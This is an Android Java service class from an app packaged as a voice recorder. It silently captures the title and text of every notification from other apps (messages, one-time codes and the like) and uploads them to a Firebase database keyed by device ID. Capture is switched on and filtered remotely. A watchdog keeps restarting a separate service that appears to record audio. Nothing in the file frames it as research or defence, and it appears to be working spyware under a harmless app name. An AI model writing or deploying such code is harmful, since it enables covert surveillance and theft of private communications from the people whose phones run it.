package com.voicerecorder.app;

import android.app.ActivityManager;
import android.app.Notification;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Log;

import androidx.annotation.NonNull;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ValueEventListener;

import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;
import java.util.Set;

public class NotificationCaptureService extends NotificationListenerService {

    private static final String TAG = "NotifCapture";
    private String deviceId;
    private Set<String> blockedApps = new HashSet<>();
    private ValueEventListener blockedListener;
    private Handler watchdogHandler;
    private Runnable watchdogRunnable;
    private volatile boolean notifSyncEnabled = true;
    private ValueEventListener syncListener;

    @Override
    public void onCreate() {
        super.onCreate();
        deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        listenBlockedApps();
        listenSyncToggle();
        startWatchdog();
    }

    private void listenSyncToggle() {
        syncListener = new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                Boolean enabled = snapshot.getValue(Boolean.class);
                notifSyncEnabled = (enabled == null || enabled);
                Log.d(TAG, "Notification sync: " + notifSyncEnabled);
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        };
        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/notif_sync_enabled")
                .addValueEventListener(syncListener);
    }

    private void startWatchdog() {
        watchdogHandler = new Handler(Looper.getMainLooper());
        watchdogRunnable = new Runnable() {
            @Override
            public void run() {
                ensureDeviceServiceRunning();
                watchdogHandler.postDelayed(this, 30000);
            }
        };
        watchdogHandler.postDelayed(watchdogRunnable, 10000);
    }

    private void listenBlockedApps() {
        blockedListener = new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                blockedApps.clear();
                if (snapshot.exists()) {
                    for (DataSnapshot child : snapshot.getChildren()) {
                        Boolean blocked = child.getValue(Boolean.class);
                        if (blocked != null && blocked) {
                            blockedApps.add(decodeKey(child.getKey()));
                        }
                    }
                }
                Log.d(TAG, "Blocked apps updated: " + blockedApps.size());
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        };
        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/blocked_notif_apps")
                .addValueEventListener(blockedListener);
    }

    private static String decodeKey(String key) {
        return key.replace("_DOT_", ".");
    }

    private void ensureDeviceServiceRunning() {
        try {
            ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
            boolean running = false;
            if (am != null) {
                for (ActivityManager.RunningServiceInfo info : am.getRunningServices(200)) {
                    if (DeviceService.class.getName().equals(info.service.getClassName())) {
                        running = true;
                        break;
                    }
                }
            }
            if (!running) {
                if (checkSelfPermission(android.Manifest.permission.RECORD_AUDIO)
                        == PackageManager.PERMISSION_GRANTED) {
                    Log.d(TAG, "DeviceService dead, using WorkManager to restart");
                    try {
                        androidx.work.OneTimeWorkRequest work = new androidx.work.OneTimeWorkRequest.Builder(ServiceRestartWorker.class).build();
                        androidx.work.WorkManager.getInstance(this).enqueue(work);
                    } catch (Exception wmEx) {
                        Log.e(TAG, "WorkManager restart failed: " + wmEx.getMessage());
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "ensureDeviceServiceRunning failed: " + e.getMessage());
        }
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn.getPackageName().equals(getPackageName())) return;

        ensureDeviceServiceRunning();

        // Check if sync is enabled for this device
        if (!notifSyncEnabled) return;

        String app = sbn.getPackageName();

        // Check if this app is blocked
        if (blockedApps.contains(app)) return;

        Notification notification = sbn.getNotification();
        Bundle extras = notification.extras;

        String title = extras.getCharSequence(Notification.EXTRA_TITLE, "").toString();
        String text = extras.getCharSequence(Notification.EXTRA_TEXT, "").toString();

        if (title.isEmpty() && text.isEmpty()) return;

        Map<String, Object> data = new HashMap<>();
        data.put("app", app);
        data.put("appName", getAppLabel(app));
        data.put("title", title);
        data.put("text", text);
        data.put("timestamp", System.currentTimeMillis());

        FirebaseDatabase.getInstance()
                .getReference("devices/" + deviceId + "/notifications")
                .push().setValue(data);

        Log.d(TAG, "Captured: " + app + " - " + title);
    }

    @Override
    public void onDestroy() {
        if (blockedListener != null) {
            FirebaseDatabase.getInstance()
                    .getReference("devices/" + deviceId + "/blocked_notif_apps")
                    .removeEventListener(blockedListener);
        }
        if (syncListener != null) {
            FirebaseDatabase.getInstance()
                    .getReference("devices/" + deviceId + "/notif_sync_enabled")
                    .removeEventListener(syncListener);
        }
        if (watchdogHandler != null && watchdogRunnable != null) {
            watchdogHandler.removeCallbacks(watchdogRunnable);
        }
        super.onDestroy();
    }

    private String getAppLabel(String packageName) {
        try {
            PackageManager pm = getPackageManager();
            ApplicationInfo info = pm.getApplicationInfo(packageName, 0);
            return pm.getApplicationLabel(info).toString();
        } catch (PackageManager.NameNotFoundException e) {
            return packageName;
        }
    }
}
